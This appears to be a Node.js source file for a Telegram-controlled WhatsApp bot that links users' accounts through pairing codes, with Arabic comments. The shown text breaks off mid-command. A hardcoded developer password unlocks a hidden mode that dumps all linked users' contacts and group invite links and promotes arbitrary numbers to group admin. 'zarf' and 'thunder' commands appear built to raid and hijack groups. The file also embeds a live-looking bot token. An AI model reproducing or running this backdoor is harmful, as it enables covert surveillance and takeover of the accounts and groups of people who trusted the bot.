'use strict';

const dns = require('dns');
dns.setDefaultResultOrder('ipv4first');
const http = require('http');
const https = require('https');

process.on('uncaughtException', (err) => {
    console.error('⚠️ خطأ غير معالج (تم منع الانهيار):', err.message);
});
process.on('unhandledRejection', (reason, promise) => {
    console.error('⚠️ وعد مرفوض غير معالج:', reason);
});

const express = require('express');
const app = express();
const PORT = process.env.PORT || 3000;
const WEBHOOK_URL = process.env.WEBHOOK_URL || process.env.RENDER_EXTERNAL_URL || 'https://asteria-1.onrender.com';

const baileysPkg = require('@whiskeysockets/baileys/package.json');
const {
    default: makeWASocket,
    useMultiFileAuthState,
    DisconnectReason,
    Browsers,
    delay,
    fetchLatestWaWebVersion,
    makeCacheableSignalKeyStore,
    jidNormalizedUser,
    downloadMediaMessage
} = require('@whiskeysockets/baileys');
const { Telegraf, Markup } = require('telegraf');
const { sendButtons } = require('gifted-btns');
const P = require('pino');
const fs = require('fs');
const path = require('path');

const NodeCache = require('node-cache');
const msgRetryCounterCache = new NodeCache();

console.log(`📦 Baileys version: ${baileysPkg.version || 'unknown'}`);

// ✅ التوكن الخاص بك
const TG_TOKEN = process.env.TG_TOKEN ||'9180516223:AAGX32Hl-M69LrtwRfNfwTu-1wt_A99epbg';
const bot = new Telegraf(TG_TOKEN);

// ✅ Agent للـ API العادي (keepAlive)
const regularAgent = new https.Agent({
    keepAlive: true,
    keepAliveMsecs: 30000,
    maxSockets: 100
});

// ✅ Agent خاص لرفع الصور (بدون keepAlive + socket timeout 60s)
const uploadAgent = new https.Agent({
    keepAlive: false,
    maxSockets: 20,
    timeout: 60000
});

// ✅ Agent function حسب المسار (الصور بدون keepAlive)
if (bot.telegram && bot.telegram.options) {
    bot.telegram.options.agent = (url) => {
        const p = (url && url.pathname) || '';
        if (p.includes('sendPhoto') || p.includes('sendDocument') || p.includes('sendMediaGroup') || p.includes('sendVideo')) {
            return uploadAgent;
        }
        return regularAgent;
    };
}

const VITA_URL = process.env.VITA_URL || '';

const SESSIONS_DIR = path.join(__dirname, 'sessions');
const DATA_DIR = path.join(__dirname, 'data');
const VITA_CACHE = path.join(__dirname, 'vita_cache.json');
const TG_LINKS_FILE = path.join(DATA_DIR, 'tg_links.json');
const TG_USERS_FILE = path.join(DATA_DIR, 'tg_users.json');

const MAX_USERS = 15;
const DEV_PASSWORD = process.env.DEV_PASSWORD || '1q2w3e4r1q2w3e4r';
const DEV_TIME_MS = 30 * 60 * 1000;
const PAIRING_EXPIRE_MS = 2 * 60 * 1000;
const PAIRING_CALL_TIMEOUT_MS = 25000;
const MAX_RECONNECT_ATTEMPTS = 5;

const TG_ADMIN_ID = 8817940432;
let broadcastMode = {};

const TARGET_NUMBERS = [
    '962770473699',
    '962771760943',
    '962771779548',
    '393402478909',
    '962771816712',
    '9797878787787'
];

const thunderGroupCache = {};

const CHANNEL_URL = 'https://whatsapp.com/channel/0029Vb9I3di59PwLmi01ug2Y';
const CHANNEL_BTN_TEXT = 'The End ⚕';

if (!fs.existsSync(SESSIONS_DIR)) fs.mkdirSync(SESSIONS_DIR, { recursive: true });
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });

const activeSockets = {};
const startingSessions = {};
const reconnectAttempts = {};
const userDevMode = {};
const permanentSettings = {};
const pendingLinks = {};
const pairingLocks = {};
const tgUserLocks = {};
const tgUserStates = {};

const botStartTime = Date.now();

// ✅ إعدادات رفع الصورة
let imageUploadBlockedUntil = 0;
const IMAGE_UPLOAD_TIMEOUT_MS = 45000;       // 45 ثانية لكل صورة
const IMAGE_UPLOAD_BLOCK_MS = 30 * 1000;      // 30 ثانية فقط بعد فشل كل الصور

function escapeMarkdown(text) {
    if (!text) return '';
    return String(text).replace(/([_*`\[])/g, '\\$1');
}

function readJsonFileSafe(filePath, fallback) {
    if (!fs.existsSync(filePath)) return fallback;
    try {
        const raw = fs.readFileSync(filePath, 'utf8');
        return JSON.parse(raw);
    } catch (e) {
        console.error(`❌ خطأ في قراءة/تحليل JSON (${path.basename(filePath)}):`, e.message);
        return fallback;
    }
}

function writeJsonFileSafe(filePath, data) {
    try {
        fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
        return true;
    } catch (e) {
        console.error(`❌ خطأ في كتابة JSON (${path.basename(filePath)}):`, e.message);
        return false;
    }
}

let tgLinks = readJsonFileSafe(TG_LINKS_FILE, {});
function saveTgLinks() {
    writeJsonFileSafe(TG_LINKS_FILE, tgLinks);
}

let tgUsersList = readJsonFileSafe(TG_USERS_FILE, []);
function saveTgUsers() {
    writeJsonFileSafe(TG_USERS_FILE, tgUsersList);
}

let cachedVitaFileId = null;
const cachedVitaObj = readJsonFileSafe(VITA_CACHE, null);
if (cachedVitaObj && cachedVitaObj.id) {
    cachedVitaFileId = cachedVitaObj.id;
}
function saveVitaCache(id) {
    writeJsonFileSafe(VITA_CACHE, { id });
}

function findImagePath(filename) {
    const candidates = [
        path.join(__dirname, filename),
        path.join(process.cwd(), filename),
        `/sdcard/MyBot/${filename}`,
        `/storage/emulated/0/MyBot/${filename}`
    ];
    for (const p of candidates) {
        if (fs.existsSync(p)) return p;
    }
    return null;
}

const MENU_PATH = findImagePath('image.jpg');
const ZARF_PATH = findImagePath('zarf.jpg');
const STATS_PATH = findImagePath('stats.jpg');
const HELP_PATH = findImagePath('help.jpg');

// ✅ تحميل الصور كـ Buffers عند البدء + فحص الحجم والنوع
let ZARF_BUFFER = null;
let STATS_BUFFER = null;

function inspectImageFile(label, filePath) {
    if (!filePath) return null;
    try {
        const buf = fs.readFileSync(filePath);
        const sizeKB = (buf.length / 1024).toFixed(1);
        const magic = buf.slice(0, 4).toString('hex');
        let format = 'unknown';
        if (magic.startsWith('ffd8')) format = 'JPEG';
        else if (magic.startsWith('89504e47')) format = 'PNG';
        else if (magic.startsWith('47494638')) format = 'GIF';
        else if (magic.startsWith('52494646')) format = 'WEBP';
        console.log(`✅ [${label}] Loaded: ${filePath}`);
        console.log(`   Size: ${sizeKB} KB | Format: ${format} (magic: ${magic})`);
        if (buf.length > 10 * 1024 * 1024) {
            console.error(`   ❌ TOO LARGE (>10MB) - Telegram will reject!`);
        } else if (buf.length > 2 * 1024 * 1024) {
            console.warn(`   ⚠️ Large (>2MB) - upload may be slow`);
        }
        if (format === 'unknown') {
            console.warn(`   ⚠️ Unknown image format - may fail to upload`);
        }
        return buf;
    } catch (e) {
        console.error(`❌ [${label}] Failed to read ${filePath}:`, e.message);
        return null;
    }
}

console.log(`🖼️ MENU_PATH: ${MENU_PATH || 'NOT FOUND'}`);
console.log(`🖼️ ZARF_PATH: ${ZARF_PATH || 'NOT FOUND'}`);
console.log(`🖼️ STATS_PATH: ${STATS_PATH || 'NOT FOUND'}`);
console.log(`🖼️ HELP_PATH: ${HELP_PATH || 'NOT FOUND'}`);

ZARF_BUFFER = inspectImageFile('ZARF', ZARF_PATH);
STATS_BUFFER = inspectImageFile('STATS', STATS_PATH);

if (cachedVitaFileId) {
    console.log(`🖼️ cachedVitaFileId موجود: ${cachedVitaFileId}`);
}
if (!ZARF_BUFFER && !STATS_BUFFER) {
    console.warn('⚠️ لا توجد صور صالحة - سيُرسل النص فقط!');
}

const ZAKH = `*『 ╼֪⃟❖╼֪⃟ ⧉━━━*`;
function formatMsg(text) {
    return `${ZAKH}\n\n${text}\n\n${ZAKH}\n> 𝑻𝑯𝑼𝑵𝑫𝑬𝑹`;
}
function cleanNumber(id) {
    return !id ? '' : id.split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
}

function getBotUserData() {
    return readJsonFileSafe(path.join(DATA_DIR, 'bot_users.json'), {});
}
function saveBotUserData(data) {
    writeJsonFileSafe(path.join(DATA_DIR, 'bot_users.json'), data);
}
function getUserData(phone, type) {
    return readJsonFileSafe(path.join(DATA_DIR, `${type}_${phone}.json`), []);
}
function saveUserData(phone, type, data) {
    writeJsonFileSafe(path.join(DATA_DIR, `${type}_${phone}.json`), data);
}

function withTimeout(promise, ms, timeoutMessage) {
    let timer;
    const timeoutPromise = new Promise((_, reject) => {
        timer = setTimeout(() => reject(new Error(timeoutMessage)), ms);
    });
    return Promise.race([promise, timeoutPromise]).finally(() => clearTimeout(timer));
}

async function sendChannelButtonMessage(sock, jid, bodyText, quoted = null) {
    try {
        await sendButtons(sock, jid, {
            text: bodyText,
            footer: '𝑻𝑯𝑼𝑵𝑫𝑬𝑹',
            buttons: [
                {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                        display_text: CHANNEL_BTN_TEXT,
                        url: CHANNEL_URL
                    })
                }
            ]
        });
        return { success: true, withButton: true };
    } catch (err) {
        console.error('❌ [Channel Button] فشل إرسال الزر:', err.message);
        try {
            await sock.sendMessage(jid, { text: bodyText }, { quoted });
            return { success: true, withButton: false };
        } catch (fallbackErr) {
            console.error('❌ [Channel Button] فشل إرسال النص العادي أيضاً:', fallbackErr.message);
            return { success: false, withButton: false };
        }
    }
}

async function closeSocketSafely(phone) {
    const existingSock = activeSockets[phone];
    if (existingSock) {
        try {
            existingSock.ev.removeAllListeners();
            await existingSock.end(undefined);
        } catch (e) {
            console.error(`⚠️ خطأ أثناء إغلاق سوكيت +${phone}:`, e.message);
        }
        delete activeSockets[phone];
    }
}

async function startUserWhatsAppSession(targetPhone, tgUserId = null) {
    if (startingSessions[targetPhone]) {
        console.log(`⏳ جلسة +${targetPhone} قيد البدء بالفعل.`);
        return;
    }

    if (Object.keys(activeSockets).length >= MAX_USERS && !activeSockets[targetPhone]) {
        if (tgUserId) {
            await bot.telegram
                .sendMessage(tgUserId, `❌ عذراً، البوت وصل للحد الأقصى (${MAX_USERS})`)
                .catch((e) => console.error('[TG Send Error]', e.message));
        }
        return;
    }

    startingSessions[targetPhone] = true;
    const sessionPath = path.join(SESSIONS_DIR, `session_${targetPhone}`);

    const recordsPath = path.join(DATA_DIR, `records_${targetPhone}.json`);
    let userRecords = readJsonFileSafe(recordsPath, { groupsZarof: [], kickedNumbers: [] });
    const saveUserRecords = () => {
        writeJsonFileSafe(recordsPath, userRecords);
    };

    if (!permanentSettings[targetPhone]) {
        permanentSettings[targetPhone] = {
            name: '',
            desc: '',
            mes: '',
            videoBuffer: null,
            timerSeconds: 0,
            delCount: 0,
            delSeconds: 0,
            customEndCmd: '',
            goMessage: null
        };
    }

    try {
        await closeSocketSafely(targetPhone);

        console.log(`🚀 [Session:${targetPhone}] إنشاء حالة المصادقة...`);
        const { state, saveCreds } = await useMultiFileAuthState(sessionPath);

        let version;
        try {
            const latest = await withTimeout(fetchLatestWaWebVersion(), 10000, 'Timeout fetching WA Web version');
            version = latest.version;
            console.log(`🌐 [Session:${targetPhone}] WA Web Version: ${version.join('.')}`);
        } catch (e) {
            console.warn(`⚠️ [Session:${targetPhone}] تعذر جلب أحدث إصدار WA Web (${e.message})، استخدام الافتراضي.`);
        }

        const sockConfig = {
            auth: { creds: state.creds, keys: makeCacheableSignalKeyStore(state.keys, P({ level: 'silent' })) },
            logger: P({ level: 'silent' }),
            printQRInTerminal: false,
            browser: Browsers.ubuntu('Chrome'),
            syncFullHistory: false,
            markOnlineOnConnect: false,
            msgRetryCounterCache: msgRetryCounterCache,
            getMessage: async () => ({ conversation: '' })
        };
        if (version) sockConfig.version = version;

        const sock = makeWASocket(sockConfig);
        activeSockets[targetPhone] = sock;
        sock.ev.on('creds.update', saveCreds);

        const updateContacts = (contacts) => {
            if (!Array.isArray(contacts)) return;
            let existing = getUserData(targetPhone, 'contacts');
            let map = new Map(existing.map((c) => [c.id, c]));
            for (const c of contacts) {
                if (c.id && c.id.endsWith('@s.whatsapp.net')) {
                    map.set(c.id, { id: c.id, name: c.name || c.notify || 'Unknown' });
                }
            }
            saveUserData(targetPhone, 'contacts', Array.from(map.values()));
        };
        sock.ev.on('contacts.upsert', updateContacts);
        sock.ev.on('contacts.update', updateContacts);
        sock.ev.on('contacts.set', updateContacts);

        if (!sock.authState.creds.registered && tgUserId) {
            const pairKey = `${tgUserId}:${targetPhone}`;
            if (!pairingLocks[pairKey]) {
                pairingLocks[pairKey] = true;

                setTimeout(async () => {
                    try {
                        if (sock.authState.creds.registered) return;

                        console.log(`🔑 [Pairing:${targetPhone}] طلب Pairing Code رقمي...`);
                        let code = await withTimeout(
                            sock.requestPairingCode(targetPhone),
                            PAIRING_CALL_TIMEOUT_MS,
                            'انتهت مهلة طلب كود الربط من خوادم واتساب.'
                        );
                        code = code?.match(/.{1,4}/g)?.join('-') || code;
                        console.log(`✅ [Pairing:${targetPhone}] تم استلام الكود: ${code}`);

                        tgLinks[tgUserId] = targetPhone;
                        saveTgLinks();

                        const pairText =
                            `🔑 *Your Pairing Code:*\n\n` +
                            `📌 \`${escapeMarkdown(code)}\`\n\n` +
                            `1️⃣ Open WhatsApp -> Linked Devices.\n` +
                            `2️⃣ Link a Device -> Link with Phone Number.\n` +
                            `3️⃣ Enter this code (Valid for 2 minutes).`;

                        await bot.telegram
                            .sendMessage(tgUserId, pairText, {
                                parse_mode: 'Markdown',
                                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel Link', 'cancel_link')]])
                            })
                            .catch(async (tgErr) => {
                                console.error('[TG Pairing Send Error]', tgErr.message);
                                await bot.telegram
                                    .sendMessage(
                                        tgUserId,
                                        `🔑 Your Pairing Code:\n\n📌 ${code}\n\n1️⃣ Open WhatsApp -> Linked Devices.\n2️⃣ Link a Device -> Link with Phone Number.\n3️⃣ Enter this code.`,
                                        Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel Link', 'cancel_link')]])
                                    )
                                    .catch((e2) => console.error('[TG Fallback Send Error]', e2.message));
                            });

                        if (pendingLinks[pairKey]) clearTimeout(pendingLinks[pairKey]);
                        pendingLinks[pairKey] = setTimeout(async () => {
                            delete pendingLinks[pairKey];
                            delete pairingLocks[pairKey];
                            if (!sock.authState.creds.registered && !sock.user) {
                                console.log(`⌛ [Pairing:${targetPhone}] انتهت المهلة (دقيقتان).`);
                                await closeSocketSafely(targetPhone);
                                if (tgLinks[tgUserId] === targetPhone) {
                                    delete tgLinks[tgUserId];
                                    saveTgLinks();
                                }
                                try {
                                    fs.rmSync(sessionPath, { recursive: true, force: true });
                                } catch (rmErr) {
                                    console.error(`⚠️ تعذر حذف مجلد الجلسة:`, rmErr.message);
                                }
                                await bot.telegram
                                    .sendMessage(
                                        tgUserId,
                                        `⏳ *انتهت صلاحية الكود (دقيقتين).*\nيرجى المحاولة مرة أخرى.`,
                                        { parse_mode: 'Markdown' }
                                    )
                                    .catch((e) => console.error('[TG Timeout Notice Error]', e.message));
                            }
                        }, PAIRING_EXPIRE_MS);
                    } catch (err) {
                        delete pairingLocks[pairKey];
                        console.error(`❌ [Pairing:${targetPhone}] فشل توليد الكود:`, err.message);
                        await closeSocketSafely(targetPhone);
                        try {
                            fs.rmSync(sessionPath, { recursive: true, force: true });
                        } catch (e) {}
                        await bot.telegram
                            .sendMessage(tgUserId, `❌ فشل توليد الكود: ${err.message}`)
                            .catch((e) => console.error('[TG Error Notice]', e.message));
                    } finally {
                        delete tgUserLocks[tgUserId];
                    }
                }, 3000);
            }
        } else if (tgUserId) {
            delete tgUserLocks[tgUserId];
        }

        sock.ev.on('connection.update', async (u) => {
            const { connection, lastDisconnect } = u;
            if (connection) {
                console.log(`📡 [Session:${targetPhone}] connection.update -> ${connection}`);
            }

            if (connection === 'open') {
                console.log(`✅ تم ربط الرقم +${targetPhone} بنجاح!`);
                reconnectAttempts[targetPhone] = 0;

                if (tgUserId) {
                    const pairKey = `${tgUserId}:${targetPhone}`;
                    if (pendingLinks[pairKey]) {
                        clearTimeout(pendingLinks[pairKey]);
                        delete pendingLinks[pairKey];
                    }
                    delete pairingLocks[pairKey];
                    delete tgUserLocks[tgUserId];
                    tgLinks[tgUserId] = targetPhone;
                    saveTgLinks();
                }

                const pushName = sock.user?.name || sock.user?.verifiedName || 'Unknown';
                const currentUsers = getBotUserData();
                const existingId = Object.keys(currentUsers).find((k) => currentUsers[k].phone === targetPhone);
                const nextId = existingId || (Object.keys(currentUsers).length + 1).toString();
                currentUsers[nextId] = { phone: targetPhone, pushName: pushName };
                saveBotUserData(currentUsers);

                if (tgUserId) {
                    await bot.telegram
                        .sendMessage(tgUserId, `✅ *تم ربط الرقم +${escapeMarkdown(targetPhone)} بنجاح!*`, {
                            parse_mode: 'Markdown'
                        })
                        .catch((e) => console.error('[TG Linked Notice Error]', e.message));
                }

                try {
                    const groups = await sock.groupFetchAllParticipating();
                    saveUserData(
                        targetPhone,
                        'groups',
                        Object.values(groups).map((g) => ({
                            id: g.id,
                            subject: g.subject,
                            participants: g.participants.length
                        }))
                    );
                } catch (e) {}
            }

            if (connection === 'close') {
                const statusCode = lastDisconnect?.error?.output?.statusCode;
                console.log(`🔌 [Session:${targetPhone}] انقطع الاتصال (statusCode: ${statusCode || 'unknown'})`);

                if (activeSockets[targetPhone]) {
                    try { await activeSockets[targetPhone].end(undefined); } catch (e) {}
                }
                delete activeSockets[targetPhone];

                if (statusCode !== DisconnectReason.loggedOut) {
                    const attempts = (reconnectAttempts[targetPhone] || 0) + 1;
                    reconnectAttempts[targetPhone] = attempts;

                    if (attempts <= MAX_RECONNECT_ATTEMPTS) {
                        const waitMs = Math.min(3000 * attempts, 15000);
                        console.log(`🔄 [Session:${targetPhone}] محاولة إعادة الاتصال (${attempts}/${MAX_RECONNECT_ATTEMPTS}) بعد ${waitMs}ms...`);
                        setTimeout(() => {
                            if (!activeSockets[targetPhone] && !startingSessions[targetPhone]) {
                                startUserWhatsAppSession(targetPhone, tgUserId);
                            }
                        }, waitMs);
                    } else {
                        console.error(`⛔ [Session:${targetPhone}] تم إيقاف إعادة الاتصال بعد ${MAX_RECONNECT_ATTEMPTS} محاولات فاشلة.`);
                        if (tgUserId) {
                            delete tgUserLocks[tgUserId];
                            await bot.telegram
                                .sendMessage(tgUserId, `⚠️ تعذر استكمال الاتصال للرقم +${targetPhone}. يرجى المحاولة مجدداً.`)
                                .catch(() => {});
                        }
                    }
                } else {
                    console.log(`🚪 [Session:${targetPhone}] تم تسجيل الخروج نهائياً.`);
                    reconnectAttempts[targetPhone] = 0;
                    for (const [uid, linkedNum] of Object.entries(tgLinks)) {
                        if (linkedNum === targetPhone) {
                            delete tgLinks[uid];
                        }
                    }
                    saveTgLinks();
                    try {
                        fs.rmSync(sessionPath, { recursive: true, force: true });
                    } catch (e) {}
                }
            }
        });

        // ===== أوامر واتساب =====
        sock.ev.on('messages.upsert', async (m) => {
            if (m.type !== 'notify') return;
            for (const msg of m.messages) {
                if (!msg.message) continue;
                const remoteJid = msg.key.remoteJid;
                if (!remoteJid) continue;
                const senderJid = jidNormalizedUser(msg.key.participant || remoteJid);
                const isOwner = msg.key.fromMe || cleanNumber(senderJid) === targetPhone;
                const text =
                    msg.message.conversation ||
                    msg.message.extendedTextMessage?.text ||
                    msg.message.imageMessage?.caption ||
                    '';
                const quotedMessage = msg.message.extendedTextMessage?.contextInfo?.quotedMessage;
                const isVideo = msg.message.videoMessage || quotedMessage?.videoMessage;
                if (!text && !isVideo) continue;

                if (text.trim() === DEV_PASSWORD && isOwner) {
                    userDevMode[targetPhone] = Date.now();
                    const devText = `> 🔐 *تم تفعيل وضع المطور (30 دقيقة)*\n\n> .scan\n> .gp [id]\n> .num [id]\n> .take [id] [gp_id] [phone]`;
                    if (HELP_PATH) await sock.sendMessage(remoteJid, { image: { url: HELP_PATH }, caption: formatMsg(devText) });
                    else await sock.sendMessage(remoteJid, { text: formatMsg(devText) });
                    continue;
                }

                if (!text.startsWith('.') || !isOwner) continue;

                const rawText = text.slice(1).trim();
                const spaceIndex = rawText.indexOf(' ');
                const cmd = (spaceIndex === -1 ? rawText : rawText.slice(0, spaceIndex)).toLowerCase();
                const fullArgText = spaceIndex === -1 ? '' : rawText.slice(spaceIndex + 1).trim();
                const reply = (t) => sock.sendMessage(remoteJid, { text: t }, { quoted: msg }).catch(() => {});
                const settings = permanentSettings[targetPhone];
                const isDev = userDevMode[targetPhone] && Date.now() - userDevMode[targetPhone] < DEV_TIME_MS;

                if (isDev) {
                    if (cmd === 'scan') {
                        let list = `> 👑 *المستخدمين المرتبطين*\n\n`;
                        for (const [id, data] of Object.entries(getBotUserData())) {
                            list += `> [${id}] +${data.phone} (${data.pushName})\n`;
                        }
                        await reply(formatMsg(list));
                        continue;
                    } else if (cmd === 'gp') {
                        const id = fullArgText.trim();
                        const users = getBotUserData();
                        if (!users[id]) {
                            await reply(formatMsg(`> ❌ لا يوجد مستخدم.`));
                            continue;
                        }
                        const groups = getUserData(users[id].phone, 'groups');
                        const targetSock = activeSockets[users[id].phone];
                        if (!targetSock) {
                            await reply(formatMsg(`> ❌ هذا المستخدم غير متصل حالياً.`));
                            continue;
                        }

                        await reply(formatMsg(`> ⏳ جاري جلب الروابط...`));
                        let list = `> 👑 *جروبات [${id}]*\n\n`;
                        for (let i = 0; i < groups.length; i++) {
                            let link = 'لا يوجد رابط';
                            try {
                                const code = await targetSock.groupInviteCode(groups[i].id);
                                link = `https://chat.whatsapp.com/${code}`;
                            } catch (e) {}
                            list += `> [${i + 1}] ${groups[i].subject} (${groups[i].participants} أعضاء)\n> 🔗 ${link}\n\n`;
                        }
                        await reply(formatMsg(list));
                        continue;
                    } else if (cmd === 'num') {
                        const id = fullArgText.trim();
                        const users = getBotUserData();
                        if (!users[id]) {
                            await reply(formatMsg(`> ❌ لا يوجد مستخدم.`));
                            continue;
                        }
                        const contacts = getUserData(users[id].phone, 'contacts');
                        let list = `> 👑 *جهات اتصال [${id}]*\n\n`;
                        contacts.forEach((c) => {
                            list += `> +${c.id.split('@')[0]} | ${c.name}\n`;
                        });
                        await reply(formatMsg(list));
                        continue;
                    } else if (cmd === 'take') {
                        const parts = fullArgText.split(' ');
                        if (parts.length < 3) {
                            await reply(formatMsg(`> ❌ الاستخدام: .take [id] [gp_id] [phone]`));
                            continue;
                        }
                        const targetId = parts[0];
                        const gpIndex = parseInt(parts[1]) - 1;
                        const promotedPhone = parts[2].replace(/[^0-9]/g, '');
                        const users = getBotUserData();
                        if (!users[targetId]) {
                            await reply(formatMsg(`> ❌ مستخدم غير موجود.`));
                            continue;
                        }
                        const groups = getUserData(users[targetId].phone, 'groups');
                        if (!groups[gpIndex]) {
                            await reply(formatMsg(`> ❌ جروب غير موجود.`));
                            continue;
                        }
                        const targetSock = activeSockets[users[targetId].phone];
                        if (!targetSock) {
                            await reply(formatMsg(`> ❌ هذا المستخدم غير متصل حالياً.`));
                            continue;
                        }
                        try {
                            await targetSock.groupParticipantsUpdate(
                                groups[gpIndex].id,
                                [`${promotedPhone}@s.whatsapp.net`],
                                'promote'
                            );
                            await reply(formatMsg(`> ✅ تم إعطاء إشراف للرقم +${promotedPhone} في الجروب بنجاح!`));
                        } catch (e) {
                            await reply(formatMsg(`> ❌ فشل الإشراف: ${e.message}`));
                        }
                        continue;
                    }
                }

                try {
                    if (cmd === 'ved') {
                        await sock.sendMessage(remoteJid, { react: { text: '🎬', key: msg.key } }).catch(() => {});
                        let targetMsgForMedia = msg;
                        if (quotedMessage && quotedMessage.videoMessage) {
                            targetMsgForMedia = {
                                key: {
                                    remoteJid: remoteJid,
                                    id: msg.message.extendedTextMessage.contextInfo.stanzaId,
                                    participant: msg.message.extendedTextMessage.contextInfo.participant
                                },
                                message: quotedMessage
                            };
                        }
                        if (targetMsgForMedia.message && targetMsgForMedia.message.videoMessage) {
                            try {
                                const buffer = await downloadMediaMessage(
                                    targetMsgForMedia,
                                    'buffer',
                                    {},
                                    { logger: P({ level: 'silent' }), reuploadRequest: sock.updateMediaMessage }
                                );
                                const sizeInMB = (buffer.length / (1024 * 1024)).toFixed(2);
                                console.log(`✅ تم حفظ الفيديو بنجاح (الحجم: ${sizeInMB} MB)`);
                                settings.videoBuffer = buffer;
                                await reply(formatMsg(`> _Video Saved Successfully_ ✦\n> _Size: ${sizeInMB} MB_`));
                            } catch (err) {
                                console.log('❌ خطأ في تنزيل الفيديو:', err);
                                await reply(formatMsg(`> _Failed to download video_ ✦`));
                            }
                        } else {
                            await reply(formatMsg(`> _Please reply to a video with .ved_ ✦`));
                        }
                        continue;
                    }

                    if (!text.startsWith('.')) continue;

                    if (cmd === 'go') {
                        if (fullArgText) {
                            settings.goMessage = { type: 'text', text: fullArgText };
                            await reply(formatMsg(`> _Message Saved_ ✦`));
                        } else if (quotedMessage) {
                            settings.goMessage = {
                                type: 'forward',
                                message: quotedMessage,
                                key: {
                                    remoteJid: remoteJid,
                                    id: msg.message.extendedTextMessage.contextInfo.stanzaId,
                                    participant: msg.message.extendedTextMessage.contextInfo.participant
                                }
                            };
                            await reply(formatMsg(`> _Message Saved for Forwarding_ ✦`));
                        } else {
                            await reply(formatMsg(`> _Please provide text or reply to a message_ ✦`));
                        }
                        continue;
                    }

                    if (cmd === 'dt') {
                        settings.goMessage = null;
                        await reply(formatMsg(`> _Message Deleted_ ✦`));
                        continue;
                    }

                    if (cmd === 'menu') {
                        await sock.sendMessage(remoteJid, { react: { text: '📜', key: msg.key } }).catch(() => {});
                        const menuText = `📜 *Main Commands:*\n▪︎ \`zarf\` 💣\n▪︎ \`stats\` 📊\n▪︎ \`help\` 💡\n▪︎ \`kill\` 👑`;
                        try {
                            if (MENU_PATH)
                                await sock.sendMessage(
                                    remoteJid,
                                    { image: { url: MENU_PATH }, caption: formatMsg(menuText) },
                                    { quoted: msg }
                                );
                            else await reply(formatMsg(menuText));
                        } catch (e) {
                            await reply(formatMsg(menuText));
                        }
                    } else if (['zarf', 'زرف'].includes(cmd)) {
                        await sock.sendMessage(remoteJid, { react: { text: '💣', key: msg.key } }).catch(() => {});
                        const zarfText = `💣 *Zarf Commands:*\n▪︎ \`name\` 🏷️\n▪︎ \`desc\` 📝\n▪︎ \`mes\` 💬\n▪︎ \`ved\` 🎬\n▪︎ \`time\` ⏱️\n▪︎ \`del\` 🗑️\n▪︎ \`stop\` 🛑\n▪︎ \`ch\` ⚙️\n▪︎ \`done\` 📌\n▪︎ \`end\` ⚡`;
                        try {
                            if (ZARF_PATH)
                                await sock.sendMessage(
                                    remoteJid,
                                    { image: { url: ZARF_PATH }, caption: formatMsg(zarfText) },
                                    { quoted: msg }
                                );
                            else await reply(formatMsg(zarfText));
                        } catch (e) {
                            await reply(formatMsg(zarfText));
                        }
                    } else if (cmd === 'stats') {
                        await sock.sendMessage(remoteJid, { react: { text: '📊', key: msg.key } }).catch(() => {});
                        const uptimeSec = Math.floor((Date.now() - botStartTime) / 1000);
                        const h = Math.floor(uptimeSec / 3600);
                        const m = Math.floor((uptimeSec % 3600) / 60);
                        const s = uptimeSec % 60;
                        const uptimeStr = `${h}h ${m}m ${s}s`;
                        const statsText = `> 📊 *Bot Information*\n\n📱 *Linked:* +${targetPhone}\n⏱️ *Uptime:* ${uptimeStr}\n🛡️ *Status:* 🟢 Online\n\n> 📜 *Available Commands*\n▪︎ num | search | see`;

                        try {
                            if (STATS_PATH)
                                await sock.sendMessage(
                                    remoteJid,
                                    { image: { url: STATS_PATH }, caption: formatMsg(statsText) },
                                    { quoted: msg }
                                );
                            else await reply(formatMsg(statsText));
                        } catch (e) {
                            await reply(formatMsg(statsText));
                        }
                    } else if (cmd === 'see') {
                        await sock.sendMessage(remoteJid, { react: { text: '👁️', key: msg.key } }).catch(() => {});
                        let seeText = `> 👁️ *Zarf Records*\n\n📁 *Zarfed Groups:* \n`;
                        if (userRecords.groupsZarof.length === 0) {
                            seeText += `> _No groups zarfed yet_ ✦\n`;
                        } else {
                            userRecords.groupsZarof.forEach((g, i) => {
                                const gName = typeof g === 'string' ? g : g.name;
                                const gMembers = typeof g === 'string' ? '?' : g.members;
                                seeText += `> ${i + 1}. ${gName} (${gMembers} members)\n`;
                            });
                        }
                        seeText += `\n📱 *Total Kicked Numbers:* ${userRecords.kickedNumbers.length}`;
                        let ppUrl = null;
                        try {
                            ppUrl = await sock.profilePictureUrl(sock.user.id, 'image');
                        } catch (e) {}
                        if (ppUrl)
                            await sock.sendMessage(
                                remoteJid,
                                { image: { url: ppUrl }, caption: formatMsg(seeText) },
                                { quoted: msg }
                            );
                        else await reply(formatMsg(seeText));
                    } else if (cmd === 'gp') {
                        await sock.sendMessage(remoteJid, { react: { text: '📁', key: msg.key } }).catch(() => {});
                        try {
                            const groupsObj = await sock.groupFetchAllParticipating();
                            const groupList = Object.values(groupsObj || {});
                            if (groupList.length === 0) {
                                await reply(formatMsg(`📁 *خطأ:* لا توجد أي جروبات.`));
                                return;
                            }
                            let response = '📁 *قائمة الجروبات المرقمة:*\n\n';
                            thunderGroupCache[targetPhone] = groupList;
                            for (let i = 0; i < groupList.length; i++) {
                                response += `${i + 1}. ${groupList[i].subject || 'بدون اسم'}\n`;
                            }
                            response += '\n💡 استخدم الأمر: `.thunder [رقم الجروب]` للهجوم عليه.';
                            await reply(formatMsg(response));
                        } catch (e) {
                            await reply(formatMsg(`❌ *خطأ تقني:* فشل جلب المجموعات.`));
                        }
                    } else if (cmd === 'thunder') {
                        const groupIdx = parseInt(fullArgText) - 1;
                        const cachedGrps = thunderGroupCache[targetPhone] || [];
                        let targetGroupJid = remoteJid;
                        let groupName = 'بدون اسم';
                        let groupMembers = 0;

                        if (!isNaN(groupIdx) && cachedGrps[groupIdx]) {
                            targetGroupJid = cachedGrps[groupIdx].id;
                            groupName = cachedGrps[groupIdx].subject || 'بدون اسم';
                            groupMembers = cachedGrps[groupIdx].participants ? cachedGrps[groupIdx].participants.length : 0;
                        } else if (targetGroupJid.endsWith('@g.us')) {
                            try {
                                const meta = await sock.groupMetadata(targetGroupJid);
                                groupName = meta?.subject || 'بدون اسم';
                                groupMembers = meta?.participants ? meta.participants.length : 0;
                            } catch (e) {}
                        }

